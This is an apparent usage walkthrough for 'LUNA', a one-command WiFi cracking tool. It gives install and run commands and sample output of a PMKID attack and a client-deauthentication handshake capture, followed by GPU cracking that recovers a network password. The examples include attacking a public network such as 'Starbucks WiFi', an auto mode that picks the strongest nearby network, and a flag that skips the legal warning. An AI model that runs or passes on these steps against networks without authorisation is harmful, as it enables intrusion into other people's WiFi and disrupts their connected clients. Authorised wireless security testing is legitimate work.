# 🌙 LUNA - Usage Walkthrough

## Installation

### Step 1: Install System Dependencies
```bash
sudo apt update
sudo apt install -y aircrack-ng hashcat hcxdumptool hcxtools python3-pip
```

### Step 2: Install Python Dependencies
```bash
cd /home/j0j0m0j0/MilkyWay_Galaxy_Project/LUNA
pip3 install -r requirements.txt
```

---

## Running LUNA

### Basic Scan Mode
```bash
sudo python3 luna.py --interface wlan0 --scan
```

---

## Example Output

### 1. Startup Banner
```
             _..-''''''-.._
           .'      🌙      '.
          /    *        *    \
         ;        *    *      ;
         |     *        *     |
         ;   *      *         ;
          \      *     *     /
           '.      *       .'
             '-..______..-'

    ██╗     ██╗   ██╗███╗   ██╗ █████╗ 
    ██║     ██║   ██║████╗  ██║██╔══██╗
    ██║     ██║   ██║██╔██╗ ██║███████║
    ██║     ██║   ██║██║╚██╗██║██╔══██║
    ███████╗╚██████╔╝██║ ╚████║██║  ██║
    ╚══════╝ ╚═════╝ ╚═╝  ╚═══╝╚═╝  ╚═╝
    Automated WiFi Penetration Testing

made by J0J0M0J0
One Command. Any WiFi. Automatic.
```

### 2. Legal Warning
```
╭─────────────────── ⚠️  LEGAL DISCLAIMER ───────────────────╮
│                                                             │
│ ⚠️  LEGAL WARNING ⚠️                                        │
│                                                             │
│ LUNA is for AUTHORIZED SECURITY TESTING ONLY.              │
│                                                             │
│ Unauthorized access to WiFi networks is ILLEGAL and may    │
│ result in:                                                  │
│ - Criminal prosecution                                      │
│ - Fines up to $250,000                                      │
│ - Imprisonment up to 10 years                               │
│                                                             │
│ By using LUNA, you agree that:                             │
│ - You have WRITTEN AUTHORIZATION to test the target        │
│ - You will use LUNA ONLY on networks you own               │
│ - You accept FULL RESPONSIBILITY for your actions          │
│                                                             │
│ Type 'I AGREE' to continue (or 'exit' to quit):            │
╰─────────────────────────────────────────────────────────────╯

I AGREE
```

### 3. Monitor Mode Activation
```
Enabling monitor mode on wlan0...
✓ Monitor mode enabled: wlan0mon
```

### 4. Network Scanning
```
Scanning for networks...
Scanning on wlan0mon for 10 seconds...

                    Available Networks                     
┏━━━┳━━━━━━━━━━━━━━━━┳━━━━━━━━━━━━━━━━━━━┳━━━━┳━━━━━┳━━━━━━┳━━━━━━━━━┓
┃ # ┃ SSID           ┃ BSSID             ┃ CH ┃ PWR ┃ ENC  ┃ CLIENTS ┃
┡━━━╇━━━━━━━━━━━━━━━━╇━━━━━━━━━━━━━━━━━━━╇━━━━╇━━━━━╇━━━━━━╇━━━━━━━━━┩
│ 1 │ Home WiFi      │ AA:BB:CC:DD:EE:FF │ 6  │ -45 │ WPA2 │ 3       │
│ 2 │ Neighbor_5G    │ 11:22:33:44:55:66 │ 36 │ -52 │ WPA3 │ 1       │
│ 3 │ Guest Network  │ 77:88:99:AA:BB:CC │ 11 │ -67 │ WPA2 │ 0       │
│ 4 │ Starbucks WiFi │ 99:AA:BB:CC:DD:EE │ 1  │ -72 │ WPA2 │ 5       │
│ 5 │ TP-Link_2.4GHz │ FF:EE:DD:CC:BB:AA │ 6  │ -80 │ WPA2 │ 2       │
└───┴────────────────┴───────────────────┴────┴─────┴──────┴─────────┘

Select target (1-5) or 'auto' for strongest: 1
```

### 5. Target Selection
```
Target Selected:
  SSID: Home WiFi
  BSSID: AA:BB:CC:DD:EE:FF
  Channel: 6
  Encryption: WPA2
  Clients: 3
```

### 6. Attack Selection
```
Selected Attack: PMKID Attack
Captures PMKID from router without clients. Fast offline cracking.
```

### 7. PMKID Attack Execution
```
Executing PMKID Attack...
Capturing PMKID from router...
✓ PMKID captured successfully
Converting to Hashcat format...
✓ Converted to Hashcat format
```

### 8. Wordlist Generation
```
Generating intelligent wordlist...
✓ SSID-based patterns: 45 words
✓ Common passwords: 87 words
✓ Number combinations: 23 words
✓ Total wordlist size: 155 words
```

### 9. GPU Cracking
```
Starting GPU-accelerated cracking...
GPU Detected: NVIDIA GeForce RTX 3080
Cracking in progress...
This may take a while depending on wordlist size and GPU power

✓ PASSWORD FOUND: HomeWifi2024!
```

### 10. Success Display
```
═══════════════════════════════════════
           SUCCESS!           
═══════════════════════════════════════

  SSID: Home WiFi
  Password: HomeWifi2024!
  Method: PMKID Attack
  Time: 47 seconds

  Saved to: logs/Home_WiFi_20240102.txt
```

### 11. Cleanup
```
Disabling monitor mode...
✓ Monitor mode disabled
```

---

## Alternative: Handshake Capture Attack

If PMKID fails or target has clients, LUNA automatically tries Handshake Capture:

```
Selected Attack: Handshake Capture
Deauthenticates clients to capture 4-way handshake. GPU cracking.

Executing Handshake Capture Attack...
Starting capture on channel 6...
Deauthenticating clients...
Waiting for handshake capture (30 seconds)...
Checking for captured handshake...
✓ Handshake captured successfully
Converting to Hashcat format...
✓ Converted to Hashcat format

Generating intelligent wordlist...
✓ SSID-based patterns: 45 words
✓ Common passwords: 87 words
✓ Number combinations: 23 words
✓ Total wordlist size: 155 words

Starting GPU-accelerated cracking...
GPU Detected: NVIDIA GeForce RTX 3080
Cracking in progress...

✓ PASSWORD FOUND: HomeWifi2024!

═══════════════════════════════════════
           SUCCESS!           
═══════════════════════════════════════

  SSID: Home WiFi
  Password: HomeWifi2024!
  Method: Handshake Capture
  Time: 89 seconds

  Saved to: logs/Home_WiFi_20240102.txt
```

---

## Auto Mode (Fastest)

```bash
sudo python3 luna.py --interface wlan0 --auto
```

Output:
```
Scanning for networks...
Auto-selected: Home WiFi (Power: -45 dBm)

[... attack proceeds automatically ...]
```

---

## Target Specific Network

```bash
sudo python3 luna.py --interface wlan0 --target "Starbucks WiFi"
```

Output:
```
Scanning for networks...
Target 'Starbucks WiFi' found

[... attack proceeds ...]
```

---

## Failure Scenario

If password is not in wordlist:

```
Starting GPU-accelerated cracking...
Cracking in progress...

✗ Password not found in wordlist

Suggestions:
  - Try a different attack method
  - Use a larger wordlist (rockyou.txt)
  - Try brute-force with Hashcat rules
```

---

## File Structure After Run

```
LUNA/
├── luna.py
├── logs/
│   ├── luna_session_20240102_143022.log
│   └── Home_WiFi_20240102.txt
├── core/
├── attacks/
├── wordlists/
└── cracking/
```

**Result File** (`logs/Home_WiFi_20240102.txt`):
```
SSID: Home WiFi
Password: HomeWifi2024!
Method: PMKID Attack
Duration: 47 seconds
Timestamp: 2024-01-02T14:30:22
```

---

## Command Reference

```bash
# Scan and select interactively
sudo python3 luna.py --interface wlan0 --scan

# Auto-select strongest network
sudo python3 luna.py --interface wlan0 --auto

# Target specific SSID
sudo python3 luna.py --interface wlan0 --target "WiFi Name"

# Skip legal warning (use with caution)
sudo python3 luna.py --interface wlan0 --scan --no-warning
```

---

**Created by J0J0M0J0**
**One Command. Any WiFi. Automatic.**
